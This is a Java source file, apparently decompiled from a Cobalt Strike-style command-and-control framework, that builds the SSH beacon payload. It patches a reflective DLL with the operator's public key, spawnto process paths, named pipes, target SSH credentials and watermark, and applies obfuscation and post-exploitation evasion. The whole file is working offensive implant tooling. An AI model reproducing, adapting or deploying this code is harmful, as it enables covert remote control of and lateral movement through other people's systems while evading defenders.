package beacon.setup;

import beacon.BeaconPayload;
import beacon.BeaconSetup;
import beacon.Settings;
import c2profile.Profile;
import common.CommonUtils;
import common.ReflectiveDLL;
import common.SleevedResource;
import dns.AsymmetricCrypto;
import dns.QuickSecurity;
import pe.PostExObfuscator;

public class SSHAgent {
    protected String host;
    protected int port;
    protected String username;
    protected String password;
    protected String pipename;
    protected boolean pubkey;
    protected String statusp;
    protected BeaconSetup setup;
    protected Profile c2profile;

    public SSHAgent(BeaconSetup var1, Profile var2, String var3, int var4, String var5, String var6, String var7, boolean var8) {
        this.host = var3;
        this.port = var4;
        this.username = var5;
        this.password = var6;
        this.pipename = var7;
        this.pubkey = var8;
        this.setup = var1;
        this.c2profile = var2;
        this.statusp = var2.getPostExPipeName(this.getDefaultStatusPipeName());
    }

    protected String getDefaultStatusPipeName() {
        return "PIPEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";
    }

    public String getStatusPipeName() {
        return "\\\\.\\pipe\\" + this.statusp;
    }

    public byte[] export(String var1) {
        byte[] dllContent;
        if ("x86".equals(var1)) {
            dllContent = this.exportSSHStage("resources/sshagent.dll", "x86");
        } else {
            dllContent = this.exportSSHStage("resources/sshagent.x64.dll", "x64");
        }

        dllContent = CommonUtils.patch(dllContent, "\\\\.\\pipe\\" + this.getDefaultStatusPipeName(), this.getStatusPipeName());
        if (this.c2profile.option(".post-ex.smartinject")) {
            dllContent = PostExObfuscator.setupSmartInject(dllContent);
        }

        if (this.c2profile.option(".post-ex.obfuscate")) {
            PostExObfuscator postExObfuscator = new PostExObfuscator();
            postExObfuscator.process(dllContent);
            postExObfuscator.enableEvasions();
            dllContent = postExObfuscator.getImage();
        }

        return dllContent;
    }

    protected byte[] exportSSHStage(String var1, String var2) {
        return var2.equals("x64") ? ReflectiveDLL.patchDOSHeaderX64(this.exportSSHDLL(var1)) : ReflectiveDLL.patchDOSHeader(this.exportSSHDLL(var1));
    }

    protected byte[] exportSSHDLL(String var1) {
        byte[] var2 = SleevedResource.readResource(var1);
        AsymmetricCrypto asymmetricCrypto = BeaconSetup.beacon_asymmetric();
        Settings settings = new Settings();
        settings.addInt(4, 1048576);
        settings.addData(7, asymmetricCrypto.exportPublicKey(), 256);
        settings.addString(29, this.c2profile.getString(".post-ex.spawnto_x86"), 64);
        settings.addString(30, this.c2profile.getString(".post-ex.spawnto_x64"), 64);
        settings.addString(15, this.pipename, 128);
        settings.addShort(31, QuickSecurity.getCryptoScheme());
        settings.addString(21, this.host, 256);
        settings.addShort(22, this.port);
        settings.addString(23, this.username, 128);
        settings.addInt(37, this.c2profile.getInt(".watermark"));
        settings.addString(36, this.c2profile.getString(".watermarkHash"), 32);
        if (this.pubkey) {
            settings.addString(25, this.password, 6144);
        } else {
            settings.addString(24, this.password, 128);
        }

        settings.addString(56, "SSH-2.0-" + this.c2profile.getString(".ssh_banner"), 128);
        BeaconPayload.setupPivotFrames(this.c2profile, settings);
        byte[] var5 = settings.toPatch(8192);
        var5 = BeaconPayload.beacon_obfuscate(var5);
        String var6 = CommonUtils.bString(var2);
        int var7 = var6.indexOf("AAAABBBBCCCCDDDDEEEEFFFF");
        var6 = CommonUtils.replaceAt(var6, CommonUtils.bString(var5), var7);
        return CommonUtils.toBytes(var6);
    }
}
